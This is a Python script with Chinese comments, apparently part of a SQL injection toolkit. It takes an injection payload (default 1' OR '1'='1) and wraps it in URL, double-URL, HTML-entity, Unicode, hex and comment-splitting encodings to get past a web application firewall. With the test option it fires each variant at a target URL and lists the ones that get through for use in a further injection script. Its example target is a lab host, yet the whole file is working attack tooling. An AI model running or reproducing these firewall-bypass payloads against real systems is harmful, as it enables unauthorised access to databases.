#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
多层编码 —— 一个字不变，换个外壳进去
------------------------------------------------------------------
WAF 在应用层看明文，数据库在解析前会先做自己的解码。
中间每多一层编码，就多一次"WAF 看不懂但数据库看得懂"的机会。
常见的六层：URL、双重 URL、HTML 实体、Unicode、十六进制、注释拆分。
"""
import argparse, urllib.parse

def layers(s):
    """返回 [(层名, 变形结果)]，一样输入多种外壳"""
    out = [("原文", s)]
    u1 = urllib.parse.quote(s, safe="")
    out.append(("URL 编码", u1))
    out.append(("双重 URL", urllib.parse.quote(u1, safe="")))
    out.append(("全大写 URL", "".join("%%%02X" % ord(c) for c in s)))
    out.append(("HTML 实体", "".join("&#%d;" % ord(c) if not c.isalnum() else c for c in s)))
    out.append(("Unicode 转义", "".join("\\u%04x" % ord(c) for c in s)))
    out.append(("十六进制字面量", "0x" + s.encode("utf-8").hex()))
    # 注释拆词：每两个字符之间插一个注释，浏览器/数据库都会忽略它
    # 逐字符插注释太啰嗦（长度爆炸），改成每两个字符插一次，仍然能断掉连续特征
    out.append(("隔字注释", "/**/".join(s[i:i + 2] for i in range(0, len(s), 2))))
    out.append(("注释+空格", s.replace(" ", "/**/")))
    return out

def main():
    ap = argparse.ArgumentParser(
        description="多层编码：把一段 payload 套上六种外壳，看哪种能穿过 WAF 还被数据库认。",
        epilog="例：python 06_bypass/encode_layers.py --payload \"union select 1,2,3\" --url http://lab/vuln/get?id=1 --test")
    ap.add_argument("--payload", default="1' OR '1'='1", help="要编码的原始 payload，默认一个常见注入串")
    ap.add_argument("--test", action="store_true", help="带上 --url 时逐个实测，看哪个能正常返回（不报错）")
    ap.add_argument("--url", help="实测用的 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    rows, goods = [], []
    base = None
    if a.test:
        if not a.url:
            die("--test 必须同时给 --url")
        base = http(a.url)
        if base.status == 0:
            die("连不上服务器")
        u = urllib.parse.urlparse(a.url)
        qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
        key = a.param or (list(qs)[0] if qs else None)
        if not key:
            die("URL 没有参数，用 --param 指定")
        orig = qs.get(key, ["1"])[0]

    for name, v in layers(a.payload):
        note = ""
        if a.test:
            q = dict(qs)
            q[key] = [orig + a.quote + " " + v + a.comment]
            url = u._replace(query=urllib.parse.urlencode(q, doseq=True)).geturl()
            r = http(url)
            bad_ = guess_dbms(r.text)
            note = ("报错:" + bad_) if bad_ else ("通过 %dB" % r.length)
            if not bad_:
                goods.append({"layer": name, "payload": v, "len": r.length})
        rows.append([name, v[:60], note or "-"])

    if a.json:
        json_out({"input": a.payload, "layers": [{"name": r[0], "value": r[1], "note": r[2]} for r in rows],
                  "workable": goods})
        return

    print()
    table(rows, ["层", "变形后", "实测"])
    print()
    if a.test:
        if goods:
            ok("%d 种外壳能进：%s" % (len(goods), ", ".join(g["layer"] for g in goods)))
            info("把它们拿去替换原 payload 再跑一次真正的注入脚本")
        else:
            bad("六种外壳全被挡了。往上加：--test 配 06_bypass/keyword_mutate.py 先换关键字，再套编码")
    else:
        info("加 --url 和 --test 可以逐个实测，不加就只打印")

if __name__ == "__main__":
    main()
